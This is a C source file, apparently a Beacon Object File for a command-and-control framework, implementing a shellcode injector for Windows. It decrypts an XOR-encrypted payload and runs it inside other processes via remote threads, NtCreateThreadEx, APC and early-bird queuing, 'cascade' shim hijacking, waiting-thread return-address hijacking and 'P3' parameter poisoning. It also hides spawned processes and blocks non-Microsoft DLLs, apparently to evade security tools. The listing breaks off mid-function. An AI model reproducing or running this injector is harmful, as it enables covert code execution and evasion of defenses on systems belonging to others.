/*
 * inject.c — modern shellcode injector BOF behind MOP native `shellcode`.
 *
 * Arg fields ([u32 count] + length-prefixed records):
 *   0: mode ("spawn" | "inject")
 *   1: tech ("thread" | "ntcreate" | "apc" | "cascade" | "wth" | "p3" | "p3apc")
 *   2: hostExe (skeleton path for spawn, NUL)
 *   3: pid (4 raw bytes uint32 LE, for inject)
 *   4: 16-byte XOR key || cipher(payload)
 *   5: optional flags string ("blockdll" or "" — mitigation policy on spawn)
 *
 * WTH payload MUST return cleanly via ret. P3 delivers full binary shellcode via pipe.
 */
#include "bof_util.h"
typedef struct _BOF_TI {
    unsigned char hdr[40]; HANDLE UniqueProcess; HANDLE UniqueThread;
    LONG Priority; LONG BasePriority; ULONG ContextSwitches; ULONG ThreadState; ULONG WaitReason; ULONG pad;
} BOF_TI;
_Static_assert(sizeof(BOF_TI) == 80, "BOF_TI must be 80 bytes");

typedef NTSTATUS (NTAPI *fnNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
typedef struct _BOF_THREADENTRY32 {
    DWORD dwSize; DWORD cntUsage; DWORD th32ThreadID; DWORD th32OwnerProcessID;
    LONG tpBasePri; LONG tpDeltaPri; DWORD dwFlags;
} BOF_THREADENTRY32;
__declspec(dllimport) HANDLE WINAPI CreateToolhelp32Snapshot(DWORD, DWORD);
__declspec(dllimport) BOOL WINAPI Thread32First(HANDLE, BOF_THREADENTRY32 *);
__declspec(dllimport) BOOL WINAPI Thread32Next(HANDLE, BOF_THREADENTRY32 *);

static int inject_apc_threads(DWORD pid, unsigned long long scAddr) {
    HANDLE hs = CreateToolhelp32Snapshot(0x4 /*TH32CS_SNAPTHREAD*/, 0);
    if (!hs || hs == INVALID_HANDLE_VALUE) return 0;
    BOF_THREADENTRY32 te; xzero(&te, sizeof(te)); te.dwSize = sizeof(te);
    int queued = 0;
    if (Thread32First(hs, &te)) {
        do {
            if (te.th32OwnerProcessID == pid) {
                HANDLE ht = OpenThread(0x10 /*THREAD_SET_CONTEXT*/, FALSE, te.th32ThreadID);
                if (ht) {
                    if (QueueUserAPC((PAPCFUNC)(ULONG_PTR)scAddr, ht, 0)) queued = 1;
                    CloseHandle(ht);
                    if (queued) break;
                }
            }
        } while (Thread32Next(hs, &te));
    }
    CloseHandle(hs);
    return queued;
}

static int in_module_text(const char *modName, unsigned long long ret) {
    unsigned char *m = (unsigned char *)GetModuleHandleA(modName);
    if (!m || rd16(m) != 0x5A4D) return 0;
    int ntOff = (int)rd32(m + 0x3C);
    unsigned char *nt = m + ntOff;
    if (ntOff + 264 >= 0) { /* bounds sanity */ }
    int nsec = rd16(nt + 6);
    unsigned short szopt = rd16(nt + 20);
    unsigned char *sec = nt + 24 + szopt;
    for (int i = 0; i < nsec; i++) {
        unsigned char *s = sec + i * 40;
        if (s[0] == '.' && s[1] == 't' && s[2] == 'e' && s[3] == 'x' && s[4] == 't') {
            unsigned long long lo = (unsigned long long)(ULONG_PTR)(m + rd32(s + 12));
            DWORD sz = rd32(s + 8) > rd32(s + 16) ? rd32(s + 8) : rd32(s + 16);
            return ret >= lo && ret < lo + sz;
        }
    }
    return 0;
}


static int is_clean_syscall_ret_site(unsigned long long rip) {
    if (!rip || rip < 0x10000 || rip > 0x00007FFFFFFFFFFFULL) return 0;
    const unsigned char *b = (const unsigned char *)(ULONG_PTR)rip;
    /* verify rip is inside local ntdll .text so reading 4 bytes is safe */
    if (!in_module_text("ntdll.dll", rip) || !in_module_text("ntdll.dll", rip + 4)) return 0;
    if (b[0] == 0xC3) return 1; /* at ret */
    if (b[0] == 0x0F && b[1] == 0x05 && b[2] == 0xC3) return 1; /* syscall; ret */
    return 0;
}

static int do_wth(DWORD pid, unsigned char *sc, int scLen, int isSpawn) {
    (void)isSpawn;
    if (pid == GetCurrentProcessId()) { BeaconPrintf(0, "[wth] refuse self PID %lu\n", pid); return -1; }
    HANDLE hProc = OpenProcess(0x0438 /*QUERY_INFO|VM_WRITE|VM_READ|VM_OP*/, FALSE, pid);
    if (!hProc) { BeaconPrintf(0, "[wth] OpenProcess(%lu) fail gle=%lu\n", pid, GetLastError()); return -1; }

    PROCESS_MITIGATION_USER_SHADOW_STACK_POLICY ss; xzero(&ss, sizeof(ss));
    if (GetProcessMitigationPolicy(hProc, ProcessUserShadowStackPolicy, &ss, sizeof(ss)) && ss.EnableUserShadowStack) {
        BeaconPrintf(0, "[wth] refuse: pid=%lu CET User Shadow Stack enabled\n", pid);
        CloseHandle(hProc); return -1;
    }

    fnNtQuerySystemInformation ntQsi = (fnNtQuerySystemInformation)nt_exp("NtQuerySystemInformation");
    if (!ntQsi) { BeaconPrintf(0, "[wth] NtQuerySystemInformation missing\n"); CloseHandle(hProc); return -1; }

    const int K = 4;
    unsigned long long rwVA = 0; void *rview = NULL, *lview = NULL; HANDLE hSec = NULL;
    DWORD scOff = 0x2000;
    DWORD totalSpan = (DWORD)(scOff + ((scLen + 0xFFF) & ~0xFFF));
    hSec = map_section_pair(hProc, totalSpan, &lview, &rview);
    int usedSection = hSec != NULL && lview && rview;
    if (!usedSection) {
        lview = VirtualAlloc(NULL, totalSpan, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        rview = VirtualAllocEx(hProc, NULL, totalSpan, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!lview || !rview) { BeaconPrintf(0, "[wth] alloc fail\n"); CloseHandle(hProc); return -1; }
    }
    unsigned char *baseLocal = (unsigned char *)lview, *baseRemote = (unsigned char *)rview;
    xzero(baseLocal, totalSpan);
    unsigned long long flagVA = (unsigned long long)(ULONG_PTR)baseRemote + 0x1000;
    unsigned long long shellVA = (unsigned long long)(ULONG_PTR)baseRemote + scOff;
    for (int k = 0; k < K; k++) {
        int stubOff = k * 128;
        int shellRel = (int)(scOff - (DWORD)stubOff);
        int slotRel = (0x1010 + k * 8) - stubOff;
        build_wth_stub_once(baseLocal + stubOff, shellRel, flagVA, slotRel);
    }
    xcopy(baseLocal + scOff, sc, scLen);

    if (!usedSection) {
        SIZE_T nw = 0;
        if (!WriteProcessMemory(hProc, rview, lview, totalSpan, &nw)) {
            BeaconPrintf(0, "[wth] WPM payload fail\n"); VirtualFree(lview, 0, MEM_RELEASE); CloseHandle(hProc); return -1;
        }
        VirtualFree(lview, 0, MEM_RELEASE); lview = NULL;
    } else {
        UnmapViewOfFile(lview); lview = NULL;
        CloseHandle(hSec); hSec = NULL;
    }
    DWORD oldp = 0;
    VirtualProtectEx(hProc, rview, 0x1000, PAGE_EXECUTE_READ, &oldp);
    VirtualProtectEx(hProc, baseRemote + 0x1000, 0x1000, PAGE_READWRITE, &oldp);
    VirtualProtectEx(hProc, baseRemote + scOff, (size_t)totalSpan - scOff, PAGE_EXECUTE_READ, &oldp);

    DWORD cap = 1024 * 1024, placed = 0;
    unsigned long long chosenTids[8]; xzero(chosenTids, sizeof(chosenTids));
    for (int round = 0; round < 3 && placed < (DWORD)K; round++) {
        unsigned char *buf = (unsigned char *)VirtualAlloc(NULL, cap, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!buf) break;
        ULONG retLen = 0;
        NTSTATUS st = ntQsi(5, buf, cap, &retLen);
        if (st == 0xC0000004L) { VirtualFree(buf, 0, MEM_RELEASE); cap *= 2; round--; continue; }
        if (st < 0) { VirtualFree(buf, 0, MEM_RELEASE); break; }
        DWORD validLen = retLen < cap ? retLen : cap;
        unsigned char *p = buf;
        while (p + 256 <= buf + validLen && placed < (DWORD)K) {
            DWORD nextOff = rd32(p), numThreads = rd32(p + 4);
            unsigned long long upid = rd64(p + 80);
            if (upid == (unsigned long long)pid && nextOff >= 256) {
                BOF_TI *th = (BOF_TI *)(p + 256);
                for (DWORD i = 0; i < numThreads && placed < (DWORD)K; i++) {
                    if ((unsigned long long)(ULONG_PTR)(&th[i + 1]) > (unsigned long long)(ULONG_PTR)(buf + validLen)) break;
                    if (th[i].ThreadState != 5 || th[i].WaitReason != 15) continue;
                    DWORD tid = (DWORD)(ULONG_PTR)th[i].UniqueThread;
                    int dup = 0; for (DWORD d = 0; d < placed; d++) if (chosenTids[d] == tid) dup = 1;
                    if (dup) continue;
                    HANDLE hT = OpenThread(0x0008 /*THREAD_GET_CONTEXT*/, FALSE, tid);
                    if (!hT) continue;
                    CONTEXT c1; xzero(&c1, sizeof(c1)); c1.ContextFlags = CONTEXT_CONTROL;
                    CONTEXT c2; xzero(&c2, sizeof(c2)); c2.ContextFlags = CONTEXT_CONTROL;
                    if (GetThreadContext(hT, &c1) && c1.Rsp && (c1.Rsp & 7) == 0 && c1.Rsp < 0x0000800000000000ULL && is_clean_syscall_ret_site(c1.Rip)) {
                        unsigned long long retAddr = 0; SIZE_T nr = 0;
                        if (ReadProcessMemory(hProc, (PVOID)(ULONG_PTR)c1.Rsp, &retAddr, 8, &nr) && nr == 8 && in_module_text("ntdll.dll", retAddr)) {
                            if (GetThreadContext(hT, &c2) && c2.Rsp == c1.Rsp && is_clean_syscall_ret_site(c2.Rip)) {
                                unsigned long long slotAddr = (unsigned long long)(ULONG_PTR)baseRemote + 0x1010 + placed * 8;
                                unsigned long long stubVA = (unsigned long long)(ULONG_PTR)baseRemote + placed * 128;
                                SIZE_T wn = 0, wn2 = 0;
                                int w1 = WriteProcessMemory(hProc, (PVOID)(ULONG_PTR)slotAddr, &retAddr, 8, &wn) && wn == 8;
                                int w2 = w1 && WriteProcessMemory(hProc, (PVOID)(ULONG_PTR)c1.Rsp, &stubVA, 8, &wn2) && wn2 == 8;
                                if (w2) { chosenTids[placed] = tid; placed++; }
                            }
                        }
                    }
                    CloseHandle(hT);
                }
            }
            if (!nextOff || nextOff < 256 || p + nextOff > buf + validLen) break;
            p += nextOff;
        }
        VirtualFree(buf, 0, MEM_RELEASE);
        if (placed < (DWORD)K && round < 2) Sleep(80);
    }

    if (!placed) {
        BeaconPrintf(0, "[wth] no clean WrQueue syscall-ret thread placed in pid=%lu\n", pid);
        CloseHandle(hProc); return -1;
    }
    BeaconPrintf(0, "[wth] OK pid=%lu placed=%lu threads (atomic once -> payload runs once on first wake, all threads restore)\n", pid, (unsigned long)placed);
    CloseHandle(hProc);
    return 0;
}

/* Locate ShellInfo.Buffer in child RTL_USER_PROCESS_PARAMETERS by self-verifying content match */
static unsigned long long find_shellinfo_buf(HANDLE hProc, void *pebBase, const unsigned char *expectBytes, DWORD expectLen) {
    unsigned long long procParams = 0; SIZE_T nr = 0;
    if (!ReadProcessMemory(hProc, (PBYTE)pebBase + 0x20, &procParams, 8, &nr) || !procParams) return 0;
    unsigned char params[1024]; xzero(params, sizeof(params));
    if (!ReadProcessMemory(hProc, (PVOID)(ULONG_PTR)procParams, params, sizeof(params), &nr) || nr < 128) return 0;
    for (int off = 0; off <= 1024 - 16; off += 8) {
        unsigned short slen = rd16(params + off), mlen = rd16(params + off + 2);
        unsigned long long bptr = rd64(params + off + 8);
        if (slen == expectLen && mlen >= slen && bptr > 0x10000) {
            unsigned char chk[32]; xzero(chk, 32); SIZE_T r2 = 0;
            int want = expectLen < 32 ? (int)expectLen : 32;
            if (ReadProcessMemory(hProc, (PVOID)(ULONG_PTR)bptr, chk, (SIZE_T)want, &r2) && r2 == (SIZE_T)want) {
                int eq = 1;
                for (int k = 0; k < want; k++) if (chk[k] != expectBytes[k]) { eq = 0; break; }
                if (eq) return bptr;
            }
        }
    }
    return 0;
}

static int do_p3(unsigned char *sc, int scLen, const char *hostIn, const char *techIn, int blockDll) {
    int ntTrig = str_eq(techIn, "p3apc") || str_eq(techIn, "p3nt");
    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    unsigned long long vaGetStd = (unsigned long long)(ULONG_PTR)GetProcAddress(k32, "GetStdHandle");
    unsigned long long vaVAlloc = (unsigned long long)(ULONG_PTR)GetProcAddress(k32, "VirtualAlloc");
    unsigned long long vaRead   = (unsigned long long)(ULONG_PTR)GetProcAddress(k32, "ReadFile");
    unsigned long long vaVProt  = (unsigned long long)(ULONG_PTR)GetProcAddress(k32, "VirtualProtect");
    unsigned long long vaExit   = (unsigned long long)(ULONG_PTR)GetProcAddress(k32, "ExitThread");
    unsigned long long vaWrite  = (unsigned long long)(ULONG_PTR)GetProcAddress(k32, "WriteFile");

    int bufSize = scLen + 4096;
    unsigned char *scratch = (unsigned char *)VirtualAlloc(NULL, 8192, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    unsigned char *loader = scratch;
    xzero(loader, 2048);
    int loaderLen = build_p3_loader(loader, bufSize, vaGetStd, vaVAlloc, vaRead, vaVProt, vaExit, vaWrite);
    if (loaderLen < 100 || loaderLen > 1800) { BeaconPrintf(0, "[p3] loader bad len=%d\n", loaderLen); VirtualFree(scratch, 0, MEM_RELEASE); return -1; }
    for (int i = 0; i < loaderLen; i++) if (loader[i] == 0) { BeaconPrintf(0, "[p3] loader NUL byte — abort\n"); VirtualFree(scratch, 0, MEM_RELEASE); return -1; }
    if (loaderLen & 1) loader[loaderLen++] = 0x90;

    SECURITY_ATTRIBUTES sa; xzero(&sa, sizeof(sa)); sa.nLength = sizeof(sa); sa.bInheritHandle = TRUE;
    HANDLE hInRd = NULL, hInWr = NULL, hOutRd = NULL, hOutWr = NULL;
    CreatePipe(&hInRd, &hInWr, &sa, (DWORD)(scLen + 16384));
    SetHandleInformation(hInWr, HANDLE_FLAG_INHERIT, 0);
    CreatePipe(&hOutRd, &hOutWr, &sa, 8192);
    SetHandleInformation(hOutRd, HANDLE_FLAG_INHERIT, 0);

    unsigned char *wideBuf = scratch + 2048; xzero(wideBuf, 2048);
    xcopy(wideBuf, loader, loaderLen);

    const char *hostDef = hostIn[0] ? hostIn : "C:\\Windows\\System32\\notepad.exe";
    WCHAR hostW[520]; int hw = 0;
    while (hostDef[hw] && hw < 510) { hostW[hw] = (WCHAR)(unsigned char)hostDef[hw]; hw++; }
    hostW[hw] = 0;

    /* Plain STARTUPINFOW for non-extended; STARTUPINFOEXW when --block-dll */
    STARTUPINFOEXW siEx; xzero(&siEx, sizeof(siEx));
    siEx.StartupInfo.cb = sizeof(STARTUPINFOW);
    siEx.StartupInfo.lpReserved = (LPWSTR)wideBuf;
    siEx.StartupInfo.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    siEx.StartupInfo.wShowWindow = SW_HIDE;
    siEx.StartupInfo.hStdInput = hInRd;
    siEx.StartupInfo.hStdOutput = hOutWr; siEx.StartupInfo.hStdError = hOutWr;

    DWORD cFlags = CREATE_NO_WINDOW; /* process starts UNSUSPENDED (P3 principle) */
    unsigned char attrBuf[256]; xzero(attrBuf, sizeof(attrBuf));
    int bdUsed = 0;
    if (blockDll) {
        typedef BOOL (WINAPI *fnInitAttr)(LPPROC_THREAD_ATTRIBUTE_LIST, DWORD, DWORD, PSIZE_T);
        typedef BOOL (WINAPI *fnUpdAttr)(LPPROC_THREAD_ATTRIBUTE_LIST, DWORD, DWORD_PTR, PVOID, SIZE_T, PVOID, PSIZE_T);
        fnInitAttr initA = (fnInitAttr)(ULONG_PTR)GetProcAddress(k32, "InitializeProcThreadAttributeList");
        fnUpdAttr updA = (fnUpdAttr)(ULONG_PTR)GetProcAddress(k32, "UpdateProcThreadAttribute");
        if (initA && updA) {
            SIZE_T asz = 0;
            initA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 1, 0, &asz);
            if (asz && asz <= 256) {
                xzero(attrBuf, 256);
                if (initA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 1, 0, &asz)) {
                    DWORD64 pol = 0x0001ULL << 44;
                    if (updA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 0, PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY, &pol, sizeof(pol), NULL, NULL)) {
                        cFlags |= EXTENDED_STARTUPINFO_PRESENT; siEx.StartupInfo.cb = sizeof(STARTUPINFOEXW); bdUsed = 1;
                    }
                }
            }
        }
    }

    /* pre-fill first 4KB of payload into pipe before child starts */
    DWORD firstChunk = (DWORD)(scLen < 4096 ? scLen : 4096), wNow = 0, wrote = 0;
    if (WriteFile(hInWr, sc, firstChunk, &wNow, NULL)) wrote += (int)wNow;

    PROCESS_INFORMATION pi; xzero(&pi, sizeof(pi));
    BOOL cok = CreateProcessW(hostW, NULL, NULL, NULL, TRUE, cFlags, NULL, NULL, (LPSTARTUPINFOW)&siEx, &pi);
    CloseHandle(hInRd); hInRd = NULL;
    CloseHandle(hOutWr); hOutWr = NULL;
    if (!cok) {
        BeaconPrintf(0, "[p3] CreateProcessW fail gle=%lu (blockdll=%d)\n", GetLastError(), blockDll);
        CloseHandle(hInWr); CloseHandle(hOutRd); VirtualFree(scratch, 0, MEM_RELEASE);
        return -1;
    }

    /* let LdrInitializeThunk and standard handles initialize in child (critical) */
    Sleep(350);

    PBI pbi; xzero(&pbi, sizeof(pbi)); ULONG rl = 0;
    unsigned long long shellBufVA = 0;
    if (NtQueryInformationProcess(pi.hProcess, 0, &pbi, sizeof(pbi), &rl) >= 0 && pbi.PebBaseAddress)
        shellBufVA = find_shellinfo_buf(pi.hProcess, pbi.PebBaseAddress, wideBuf, (DWORD)loaderLen);

    if (!shellBufVA) {
        BeaconPrintf(0, "[p3] ShellInfo.Buffer not found — terminating pid=%lu\n", pi.dwProcessId);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(hInWr); CloseHandle(hOutRd); CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        VirtualFree(scratch, 0, MEM_RELEASE); return -1;
    }

    DWORD oldProt = 0;
    if (!VirtualProtectEx(pi.hProcess, (LPVOID)(ULONG_PTR)shellBufVA, (SIZE_T)loaderLen, PAGE_EXECUTE_READWRITE, &oldProt)) {
        BeaconPrintf(0, "[p3] VirtualProtectEx RX fail gle=%lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(hInWr); CloseHandle(hOutRd); CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        VirtualFree(scratch, 0, MEM_RELEASE); return -1;
    }

    /* trigger new thread at ShellInfo loader */
    HANDLE ht = NULL;
    if (ntTrig) {
        fnNtCreateThreadEx ntCT = (fnNtCreateThreadEx)nt_exp("NtCreateThreadEx");
        if (ntCT) ntCT(&ht, 0x1FFFFF, NULL, pi.hProcess, (PVOID)(ULONG_PTR)shellBufVA, NULL, 0, 0, 0, 0, NULL);
    } else {
        ht = CreateRemoteThread(pi.hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)(ULONG_PTR)shellBufVA, NULL, 0, NULL);
    }

    /* feed remaining payload bytes through stdin pipe, then EOF */
    while (ht && wrote < scLen) {
        DWORD w = 0; DWORD toW = (DWORD)(scLen - wrote);
        if (!WriteFile(hInWr, sc + wrote, toW, &w, NULL) || w == 0) break;
        wrote += (int)w;
    }
    CloseHandle(hInWr); hInWr = NULL;

    /* collect loader status records from stdout pipe (~2.5s) */
    unsigned long long st1 = 0, st1v = 0, st2 = 0, st2v = 0;
    unsigned char sbuf[64]; xzero(sbuf, sizeof(sbuf)); int sb = 0; DWORD tStart = GetTickCount();
    while ((DWORD)(GetTickCount() - tStart) < 2500 && sb < 32) {
        DWORD av = 0;
        if (!PeekNamedPipe(hOutRd, NULL, 0, NULL, &av, NULL)) break;
        if (av > 0) {
            DWORD g = 0, want = av > (DWORD)(32 - sb) ? (DWORD)(32 - sb) : av;
            if (ReadFile(hOutRd, sbuf + sb, want, &g, NULL) && g > 0) sb += (int)g;
            else break;
        } else {
            WaitForSingleObject(pi.hProcess, 50);
        }
    }
    if (sb >= 16) { st1 = rd64(sbuf); st1v = rd64(sbuf + 8); }
    if (sb >= 32) { st2 = rd64(sbuf + 16); st2v = rd64(sbuf + 24); }
    DWORD ecode = 0xFFFFFFFFu; GetExitCodeProcess(pi.hProcess, &ecode);
    if (hOutRd) CloseHandle(hOutRd);
    if (ht) CloseHandle(ht);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    VirtualFree(scratch, 0, MEM_RELEASE);

    int ok = ht && st2 == 0x53544132ULL && st2v == (unsigned long long)scLen;
    BeaconPrintf(0, "[p3] %s pid=%lu tech=%s pipeRead=%llu/%dB loaderOK=%d blockdll=%d child=%s exitCode=%08lx\n",
        ok ? "OK" : "CHECK", pi.dwProcessId, techIn, st2v, scLen, ok ? 1 : 0, bdUsed,
        ecode == 0x103 ? "alive" : "exited", (unsigned long)ecode);
    return ok ? 0 : -1;
}

void go(char *data, int len) {
    if (!data || len < 32) { BeaconPrintf(0, "[shellcode] bad args\n"); return; }
    unsigned char *cur = (unsigned char *)data, *end = cur + len;
    unsigned int count = rd32(cur); cur += 4;
    if (count > 8) count = 8;
    unsigned char *fptr[8] = {0}; DWORD flen[8] = {0};
    for (unsigned int i = 0; i < count; i++) {
        fptr[i] = next_field(&cur, end, &flen[i]);
        if (!fptr[i]) { BeaconPrintf(0, "[shellcode] bad field %u\n", i); return; }
    }
    if (count < 5) { BeaconPrintf(0, "[shellcode] need >=5 fields\n"); return; }

    char mode[16], tech[24], host[512], flags[64];
    unsigned long ml = flen[0] < 15 ? flen[0] - 1 : 15;
    for (unsigned long i = 0; i < ml; i++) { mode[i] = (char)fptr[0][i]; } mode[ml] = 0;
    unsigned long tl = flen[1] < 23 ? flen[1] - 1 : 23;
    for (unsigned long i = 0; i < tl; i++) { tech[i] = (char)fptr[1][i]; } tech[tl] = 0;
    unsigned long hl = flen[2] < 511 ? flen[2] - 1 : 511;
    for (unsigned long i = 0; i < hl; i++) { host[i] = (char)fptr[2][i]; } host[hl] = 0;
    flags[0] = 0;
    if (count > 5 && flen[5]) {
        unsigned long fl = flen[5] < 63 ? flen[5] - 1 : 63;
        for (unsigned long i = 0; i < fl; i++) { flags[i] = (char)fptr[5][i]; } flags[fl] = 0;
    }
    int blockDll = str_eq(flags, "blockdll");

    DWORD pid = flen[3] >= 4 ? rd32(fptr[3]) : 0;
    int isSpawn = str_eq(mode, "spawn");
    int wantCascade = str_eq(tech, "cascade"), wantApc = str_eq(tech, "apc") || str_eq(tech, "earlybird");
    int wantNt = str_eq(tech, "ntcreate") || str_eq(tech, "ntcreatethreadex");

    unsigned char *key = fptr[4], *cipher = fptr[4] + 16;
    int scLen = (int)(flen[4] - 16);
    unsigned char *sc = (unsigned char *)VirtualAlloc(NULL, scLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    for (int i = 0; i < scLen; i++) sc[i] = cipher[i] ^ key[i & 15];

    /* P3 parameter poisoning (spawn only) */
    if (str_eq(tech, "p3") || str_eq(tech, "p3apc") || str_eq(tech, "p3nt")) {
        if (!isSpawn) { BeaconPrintf(0, "[p3] supported for spawn only\n"); VirtualFree(sc, 0, MEM_RELEASE); return; }
        do_p3(sc, scLen, host, tech, blockDll);
        SecureZeroMemory(sc, scLen); VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }

    /* WTH (Waiting Thread Hijacking) */
    if (str_eq(tech, "wth")) {
        if (isSpawn) {
            const char *hs = host[0] ? host : "C:\\Windows\\System32\\notepad.exe";
            STARTUPINFOA si; xzero(&si, sizeof(si)); si.cb = sizeof(si); si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
            PROCESS_INFORMATION pi; xzero(&pi, sizeof(pi));
            if (!CreateProcessA(hs, NULL, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
                BeaconPrintf(0, "[wth] spawn fail gle=%lu\n", GetLastError()); SecureZeroMemory(sc, scLen); VirtualFree(sc, 0, MEM_RELEASE); return;
            }
            pid = pi.dwProcessId;
            Sleep(500);
            do_wth(pid, sc, scLen, 1);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        } else {
            do_wth(pid, sc, scLen, 0);
        }
        SecureZeroMemory(sc, scLen); VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }

    HANDLE hProc = NULL, hMainThread = NULL;
    PROCESS_INFORMATION pi; xzero(&pi, sizeof(pi));
    if (isSpawn) {
        if (!host[0]) { int k = 0; const char *d = "C:\\Windows\\System32\\RuntimeBroker.exe"; while (*d) host[k++] = *d++; host[k] = 0; }
        char cmd[600]; cmd[0] = '"'; int p = 1;
        for (int i = 0; host[i] && p < 590; i++) cmd[p++] = host[i];
        cmd[p++] = '"'; cmd[p] = 0;
        STARTUPINFOA si; xzero(&si, sizeof(si)); si.cb = sizeof(si); si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
        unsigned char attrBuf[256]; xzero(attrBuf, sizeof(attrBuf));
        DWORD spawnFlags = CREATE_SUSPENDED | CREATE_NO_WINDOW;
        STARTUPINFOEXA siEx; xzero(&siEx, sizeof(siEx)); siEx.StartupInfo = si;
        LPSTARTUPINFOA siPtr = &si;
        if (blockDll && setup_blockdll_a(&siEx, attrBuf, &spawnFlags)) { siEx.StartupInfo = si; siPtr = (LPSTARTUPINFOA)&siEx; }
        if (!CreateProcessA(host, cmd, NULL, NULL, FALSE, spawnFlags, NULL, NULL, siPtr, &pi)) {
            BeaconPrintf(0, "[shellcode] CreateProcess fail gle=%lu (blockdll=%d)\n", GetLastError(), blockDll);
            goto out_sc;
        }
        hProc = pi.hProcess; hMainThread = pi.hThread;
        pid = pi.dwProcessId;
    } else {
        hProc = OpenProcess(0x1F0FFF /*PROCESS_ALL_ACCESS*/, FALSE, pid);
        if (!hProc) {
            BeaconPrintf(0, "[shellcode] OpenProcess(%lu) fail gle=%lu\n", pid, GetLastError());
            goto out_sc;
        }
    }

    DWORD scSpan = (DWORD)((scLen + 0xFFF) & ~0xFFF);
    size_t totalSize = (size_t)scSpan + (wantCascade && isSpawn ? 0x1000 : 0);
    void *lview = NULL, *rview = NULL;
    HANDLE hSec = map_section_pair(hProc, totalSize, &lview, &rview);
    int usedSection = hSec != NULL && lview && rview;
    if (!usedSection) {
        lview = VirtualAlloc(NULL, totalSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        rview = VirtualAllocEx(hProc, NULL, totalSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!lview || !rview) {
            BeaconPrintf(0, "[shellcode] alloc fail lview=%p rview=%p gle=%lu (section map also failed)\n", lview, rview, GetLastError());
            if (isSpawn) TerminateProcess(hProc, 1);
            if (hProc && !isSpawn) CloseHandle(hProc); else if (hProc) { CloseHandle(hProc); CloseHandle(hMainThread); }
            goto out_sc;
        }
    }
    xcopy(lview, sc, scLen);

    unsigned long long scAddr = (unsigned long long)(ULONG_PTR)rview;
    unsigned long long stubVA = (unsigned long long)(ULONG_PTR)rview + scSpan;
    unsigned long long cDllLoaded = 0, cShims = 0;
    int cascadeOk = 0;

    if (wantCascade && isSpawn) {
        fnNtQueueApcThread ntQAPC = (fnNtQueueApcThread)nt_exp("NtQueueApcThread");
        if (find_cascade_addrs(&cDllLoaded, &cShims) && ntQAPC) {
            int cl = build_cascade_stub((unsigned char *)lview + scSpan, cShims, scAddr, (unsigned long long)(ULONG_PTR)ntQAPC, 0);
            cascadeOk = (cl > 0 && cl < 400);
        }
        if (!cascadeOk) wantCascade = 0;
    }

    if (!usedSection) {
        SIZE_T nw = 0;
        if (!WriteProcessMemory(hProc, rview, lview, totalSize, &nw)) {
            BeaconPrintf(0, "[shellcode] WPM fail gle=%lu\n", GetLastError());
            if (isSpawn) TerminateProcess(hProc, 1);
            CloseHandle(hProc); if (hMainThread) CloseHandle(hMainThread);
            VirtualFree(lview, 0, MEM_RELEASE);
            goto out_sc;
        }
        SecureZeroMemory(lview, totalSize); VirtualFree(lview, 0, MEM_RELEASE); lview = NULL;
    } else {
        UnmapViewOfFile(lview); lview = NULL;
        CloseHandle(hSec); hSec = NULL;
    }

    DWORD old = 0;
    VirtualProtectEx(hProc, (void *)(ULONG_PTR)scAddr, scSpan, PAGE_EXECUTE_READ, &old);
    if (wantCascade && cascadeOk)
        VirtualProtectEx(hProc, (void *)(ULONG_PTR)(stubVA & ~0xFFFULL), 0x1000, PAGE_EXECUTE_READ, &old);

    SecureZeroMemory(sc, scLen); VirtualFree(sc, 0, MEM_RELEASE); sc = NULL;

    int ok = 0; const char *used = tech;
    if (wantCascade && cascadeOk) {
        unsigned long long enc = encode_sys_ptr(stubVA);
        unsigned char one = 1; SIZE_T wn = 0;
        if (WriteProcessMemory(hProc, (PVOID)(ULONG_PTR)cDllLoaded, &enc, 8, &wn) &&
            WriteProcessMemory(hProc, (PVOID)(ULONG_PTR)cShims, &one, 1, &wn)) {
            ok = ResumeThread(hMainThread) != (DWORD)-1;
        }
        if (ok) { BeaconPrintf(0, "[shellcode] OK tech=cascade map=%s pid=%lu sc=%luB (intra-process APC)\n", usedSection ? "section" : "va", pid, (unsigned long)scSpan); goto cleanup_proc; }
        wantApc = 1;
    }

    if (!ok && wantApc) {
        if (isSpawn) {
            fnNtQueueApcThread ntQAPC = (fnNtQueueApcThread)nt_exp("NtQueueApcThread");
            if (ntQAPC && ntQAPC(hMainThread, (PVOID)(ULONG_PTR)scAddr, NULL, NULL, NULL) >= 0)
                ok = ResumeThread(hMainThread) != (DWORD)-1;
        } else {
            ok = inject_apc_threads(pid, scAddr);
        }
        used = isSpawn ? "earlybird-apc" : "thread-apc";
    }

    if (!ok) {
        HANDLE ht = NULL; DWORD tid = 0;
        if (wantNt) {
            fnNtCreateThreadEx ntCT = (fnNtCreateThreadEx)nt_exp("NtCreateThreadEx");
            if (ntCT) ntCT(&ht, 0x1FFFFF, NULL, hProc, (PVOID)(ULONG_PTR)scAddr, NULL, 0, 0, 0, 0, NULL);
        } else {
            ht = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)(ULONG_PTR)scAddr, NULL, 0, &tid);
        }
        if (ht) {
            ok = 1; CloseHandle(ht);
